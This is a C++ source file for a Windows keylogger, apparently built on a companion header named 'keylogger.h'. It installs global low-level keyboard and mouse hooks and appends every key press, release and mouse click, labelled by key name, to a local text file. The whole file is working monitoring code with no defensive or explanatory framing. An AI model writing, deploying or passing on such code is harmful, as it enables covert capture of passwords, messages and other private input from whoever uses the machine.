#include "keylogger.h"

using namespace std;

void saveKeys(std::string keyInfo, BOOL Press){

  // Create and open a text file
  fstream MyFile("filename.txt", fstream::in | fstream::out | fstream::app);

#if DEBUG
    std::cout << "[" + keyInfo + ( Press==0 ? "-Up":"-Dn") + "]" << std::endl;
#endif

  // Write to the file
  MyFile <<"[" + keyInfo + (Press==0?"-Up":"-Dn") + "]";
  

  // Close the file
  MyFile.close();

}

        
#if KEYBOARDHOOK
LRESULT CALLBACK LoggerKeyboardProc(
   int    nCode,
   WPARAM wParam,
   LPARAM lParam
){
    bool pressed = 0;
    KBDLLHOOKSTRUCT* keyData;

    if (nCode == 0)  //check that the inout is a keystroke to be processed
    {
        keyData = (KBDLLHOOKSTRUCT*) lParam;

        if (wParam == WM_KEYDOWN || wParam == WM_SYSKEYDOWN) //check keydown press event
        {
            pressed = 1;
        }
        #if DEBUG
            std::cout << "Keycode:   ";
            std::cout << keyData->vkCode << std::endl;
        #endif
        
        switch (keyData->vkCode)
        {
        case VK_LBUTTON :
            saveKeys("LMouse", pressed);
            break;      
        case VK_RBUTTON :
            saveKeys("RMouse", pressed);
            break;  
        case VK_CANCEL :
            saveKeys("Cancel", pressed);
            break;  
        case VK_MBUTTON:
            saveKeys("MidMouse", pressed);
            break;  
        case VK_XBUTTON1:
            saveKeys("XBut1", pressed);
            break;
        case VK_XBUTTON2:
            saveKeys("XBut2", pressed);
            break;
        case VK_ESCAPE:
            saveKeys("Esc", pressed);
            break;  
        case VK_BACK:
            saveKeys("BckSpc", pressed);
            break;        
        case VK_TAB:
            saveKeys("Tab", pressed);
            break;
        case VK_CLEAR:
            saveKeys("Clear", pressed);
            break;
        case VK_RETURN:
            saveKeys("Enter", pressed);
            break;
        case VK_PAUSE:
            saveKeys("Pause", pressed);
            break;              
        case VK_DELETE:
            saveKeys("Del", pressed);
            break;
        case VK_SPACE:
            saveKeys("SpcBar", pressed);
            break;    

        case VK_SHIFT:
        case VK_LSHIFT:
        case VK_RSHIFT:
            saveKeys("Shift", pressed);
            break;

        case VK_CONTROL:
        case VK_LCONTROL:
        case VK_RCONTROL:
            saveKeys("Ctrl", pressed);
            break;

        case VK_MENU:
        case VK_LMENU:
        case VK_RMENU:
            saveKeys("Alt", pressed);
            break;
        case VK_CAPITAL:
            saveKeys("CapsLck", pressed);
            break;  
        case VK_NUMLOCK:
            saveKeys("NumLck", pressed);
            break;
        case VK_SCROLL:
            saveKeys("ScrLck", pressed);
            break;
        case VK_LWIN:
        case VK_RWIN:
            saveKeys("Win", pressed);
            break;
        case VK_APPS:
            saveKeys("Apps", pressed);
            break;
        case VK_PRIOR:
            saveKeys("PgUp", pressed);
            break;
        case VK_NEXT:
            saveKeys("PgDwn", pressed);
            break;
        case VK_END:
            saveKeys("End", pressed);
            break;
        case VK_HOME:
            saveKeys("Home", pressed);
            break;
            
        case VK_LEFT:
            saveKeys("LftArrw", pressed);
            break;  
        case VK_RIGHT:
            saveKeys("RghtArrw", pressed);
            break;  
        case VK_UP:
            saveKeys("UpArrw", pressed);
            break;  
        case VK_DOWN:
            saveKeys("DwnArrw", pressed);
            break;

        case 0x30 :
            saveKeys("0", pressed);
            break;
        case 0x31 :
            saveKeys("1", pressed);
            break;
        case 0x32 :
            saveKeys("2", pressed);
            break;
        case 0x33 :
            saveKeys("3", pressed);
            break;
        case 0x34 :
            saveKeys("4", pressed);
            break;
        case 0x35 :
            saveKeys("5", pressed);
            break;
        case 0x36 :
            saveKeys("6", pressed);
            break;
        case 0x37 :
            saveKeys("7", pressed);
            break;
        case 0x38 :
            saveKeys("8", pressed);
            break;
        case 0x39 :
            saveKeys("9", pressed);
            break;
        case 0x41 :
            saveKeys("A", pressed);
            break;
        case 0x42 :
            saveKeys("B", pressed);
            break;
        case 0x43 :
            saveKeys("C", pressed);
            break;
        case 0x44 :
            saveKeys("D", pressed);
            break;
        case 0x45 :
            saveKeys("E", pressed);
            break;
        case 0x46 :
            saveKeys("F", pressed);
            break;
        case 0x47 :
            saveKeys("G", pressed);
            break;
        case 0x48 :
            saveKeys("H", pressed);
            break;
        case 0x49 :
            saveKeys("I", pressed);
            break;
        case 0x4A :
            saveKeys("J", pressed);
            break;
        case 0x4B :
            saveKeys("K", pressed);
            break;
        case 0x4C :
            saveKeys("L", pressed);
            break;
        case 0x4D :
            saveKeys("M", pressed);
            break;
        case 0x4E :
            saveKeys("N", pressed);
            break;
        case 0x4F :
            saveKeys("O", pressed);
            break;
        case 0x50 :
            saveKeys("P", pressed);
            break;
        case 0x51 :
            saveKeys("Q", pressed);
            break;
        case 0x52 :
            saveKeys("R", pressed);
            break;
        case 0x53 :
            saveKeys("S", pressed);
            break;
        case 0x54 :
            saveKeys("T", pressed);
            break;
        case 0x55 :
            saveKeys("U", pressed);
            break;
        case 0x56 :
            saveKeys("V", pressed);
            break;
        case 0x57 :
            saveKeys("W", pressed);
            break;
        case 0x58 :
            saveKeys("X", pressed);
            break;
        case 0x59 :
            saveKeys("Y", pressed);
            break;
        case 0x5A :
            saveKeys("Z", pressed);
            break;


        case VK_SLEEP:
            saveKeys("Sleep", pressed);
            break;
            
        case VK_NUMPAD0:
            saveKeys("NmPd0", pressed);
            break;
        case VK_NUMPAD1:
            saveKeys("NmPd1", pressed);
            break;
        case VK_NUMPAD2:
            saveKeys("NmPd2", pressed);
            break;
        case VK_NUMPAD3:
            saveKeys("NmPd3", pressed);
            break;
        case VK_NUMPAD4:
            saveKeys("NmPd4", pressed);
            break;
        case VK_NUMPAD5:
            saveKeys("NmPd5", pressed);
            break;
        case VK_NUMPAD6:
            saveKeys("NmPd6", pressed);
            break;
        case VK_NUMPAD7:
            saveKeys("NmPd7", pressed);
            break;
        case VK_NUMPAD8:
            saveKeys("NmPd8", pressed);
            break;
        case VK_NUMPAD9:
            saveKeys("NmPd9", pressed);
            break;
        case VK_MULTIPLY:
            saveKeys("NmpdMul", pressed);
            break;
        case VK_ADD:
            saveKeys("NmpdAdd", pressed);
            break;
        case VK_SEPARATOR:
            saveKeys("NmPdSep", pressed);
            break;
        case VK_SUBTRACT:
            saveKeys("NmpdSub", pressed);
            break;
        case VK_DECIMAL:
            saveKeys("NmPdDec", pressed);
            break;
        case VK_DIVIDE:
            saveKeys("NmpdDiv", pressed);
            break;


        case VK_OEM_1:
            saveKeys("Oem_1", pressed);
            break;
        case VK_OEM_2:
            saveKeys("Oem_2", pressed);
            break;
        case VK_OEM_3:
            saveKeys("Oem_3", pressed);
            break;
        case VK_OEM_4:
            saveKeys("Oem_4", pressed);
            break;
        case VK_OEM_5:
            saveKeys("Oem_5", pressed);
            break;
        case VK_OEM_6:
            saveKeys("Oem_6", pressed);
            break;
        case VK_OEM_7:
            saveKeys("Oem_7", pressed);
            break;
        case VK_OEM_8:
            saveKeys("Oem_8", pressed);
            break;

        case VK_OEM_PLUS:
            saveKeys("Oem_+", pressed);
            break;
        case VK_OEM_COMMA:
            saveKeys("Oem_,", pressed);
            break;
        case VK_OEM_MINUS:
            saveKeys("Oem_-", pressed);
            break;
        case VK_OEM_PERIOD:
            saveKeys("Oem_.", pressed);
            break;
        case 0xE0:
            saveKeys("ResxE0", pressed);
            break;
        case VK_OEM_AX:
            saveKeys("Oem_Ax", pressed);
            break;
        case VK_OEM_102:
            saveKeys("Oem_102", pressed);
            break;
        case VK_ICO_HELP:
            saveKeys("IcoHlp", pressed);
            break;
        case VK_ICO_00:
            saveKeys("Ico00", pressed);
            break;

        case VK_F1 : 
            saveKeys("F1", pressed);
            break;
        case VK_F2 : 
            saveKeys("F2", pressed);
            break;
        case VK_F3 : 
            saveKeys("F3", pressed);
            break;
        case VK_F4 : 
            saveKeys("F4", pressed);
            break;
        case VK_F5 : 
            saveKeys("F5", pressed);
            break;
        case VK_F6 : 
            saveKeys("F6", pressed);
            break;
        case VK_F7 : 
            saveKeys("F7", pressed);
            break;
        case VK_F8 : 
            saveKeys("F8", pressed);
            break;
        case VK_F9 : 
            saveKeys("F9", pressed);
            break;
        case VK_F10 : 
            saveKeys("F10", pressed);
            break;
        case VK_F11 : 
            saveKeys("F11", pressed);
            break;
        case VK_F12 : 
            saveKeys("F12", pressed);
            break;
        case VK_F13 : 
            saveKeys("F13", pressed);
            break;
        case VK_F14 : 
            saveKeys("F14", pressed);
            break;
        case VK_F15 : 
            saveKeys("F15", pressed);
            break;
        case VK_F16 : 
            saveKeys("F16", pressed);
            break;
        case VK_F17 : 
            saveKeys("F17", pressed);
            break;
        case VK_F18 : 
            saveKeys("F18", pressed);
            break;
        case VK_F19 : 
            saveKeys("F19", pressed);
            break;
        case VK_F20 : 
            saveKeys("F20", pressed);
            break;
        case VK_F21 : 
            saveKeys("F21", pressed);
            break;
        case VK_F22 : 
            saveKeys("F22", pressed);
            break;
        case VK_F23 : 
            saveKeys("F23", pressed);
            break;
        case VK_F24 : 
            saveKeys("F24", pressed);
            break;
        case VK_SELECT:
            saveKeys("Selct", pressed);
            break;
        case VK_PRINT:
            saveKeys("Prntr", pressed);
            break; 
        case VK_INSERT:
            saveKeys("Ins", pressed);
            break; 
        case VK_SNAPSHOT:
            saveKeys("PrtScrn", pressed);
            break; 
        case VK_HELP:
            saveKeys("Help", pressed);
            break;
            
        case VK_VOLUME_MUTE:
            saveKeys("VolMut", pressed);
            break;
        case VK_VOLUME_UP:
            saveKeys("VolUp", pressed);
            break;
        case VK_VOLUME_DOWN:
            saveKeys("VolDown", pressed);
            break;


        default:
            break;
        }
    }
        
return CallNextHookEx(NULL, nCode, wParam, lParam);
}
#endif

#if MOUSEHOOK
LRESULT CALLBACK LoggerMouseProc(
   int    nCode,
   WPARAM wParam,
   LPARAM lParam
){
    MSLLHOOKSTRUCT * mouseData;

    if (nCode == 0)
    {
        mouseData = (MSLLHOOKSTRUCT*)lParam;
        
        switch (wParam)
        {
        case WM_MOUSEWHEEL:
#if DEBUG
            std::cout << "Scrolling :  ";
            std::cout << (INT16) (mouseData->mouseData >> 16 ) << std::endl;
#endif
            if (((INT16) (mouseData->mouseData >> 16 )) > (INT16)0)
                {
                saveKeys("MouseWhl", 0);
                } else {
                    saveKeys("MouseWhl", 1);
                }
            break;
        case  WM_LBUTTONDOWN:
            saveKeys("LMouse", 1);
            break;
        case WM_LBUTTONUP:
            saveKeys("LMouse", 0);
            break;
        case WM_MOUSEMOVE:
            break;

        case WM_RBUTTONDOWN :
            saveKeys("RMouse", 1);
            break;
        case WM_RBUTTONUP:
            saveKeys("RMouse", 0);
            break;

        case WM_XBUTTONDOWN:
        case WM_NCXBUTTONDOWN:
            saveKeys("XMouse", 1);
            break;
        case  WM_XBUTTONUP:
        case WM_NCXBUTTONUP:
            saveKeys("XMouse", 0);
            break;
        
        case WM_XBUTTONDBLCLK:
        case WM_NCXBUTTONDBLCLK:
            saveKeys("DblXMouse", 0);
            break;

            default:
            break;
        }
    }
    
    return CallNextHookEx(NULL,nCode,wParam, lParam);
}
#endif

int main() {

#if KEYBOARDHOOK
    HHOOK keyboardHookHandle;
#endif

#if MOUSEHOOK
    HHOOK mouseHookHandle;
#endif

#if KEYBOARDHOOK
    keyboardHookHandle = SetWindowsHookEx( WH_KEYBOARD_LL,  LoggerKeyboardProc, NULL, 0);
    if (keyboardHookHandle == NULL )
    {
    #if DEBUG
            std::cout << "Keyboard Hook Failed with NULL" << std::endl;
    #endif
        return -1;

    } 
    #if DEBUG
        std::cout << "Keyboard Hook Success" << std::endl;
    #endif
#endif

#if MOUSEHOOK
    mouseHookHandle = SetWindowsHookEx(WH_MOUSE_LL, LoggerMouseProc, NULL, 0);
    if (mouseHookHandle == NULL )
    {
        #if DEBUG
            std::cout << "Mouse Hook Failed with NULL" << std::endl;
        #endif
        return -1;

    } 
    #if DEBUG
        std::cout << "Mouse Hook Success" << std::endl;
    #endif
#endif

    MSG msg;
    BOOL bRet;

    while ((bRet = GetMessage(&msg, (HWND) NULL, 0, 0)) != 0) 
    {
        if (bRet == -1)
        {
            // handle the error and possibly exit
        }
        else
        { 
            TranslateMessage(&msg); 
            DispatchMessage(&msg); 
        } 
    }

#if KEYBOARDHOOK
    UnhookWindowsHookEx(keyboardHookHandle);
#endif
#if MOUSEHOOK
    UnhookWindowsHookEx(mouseHookHandle);
#endif

    return 0;
} 
 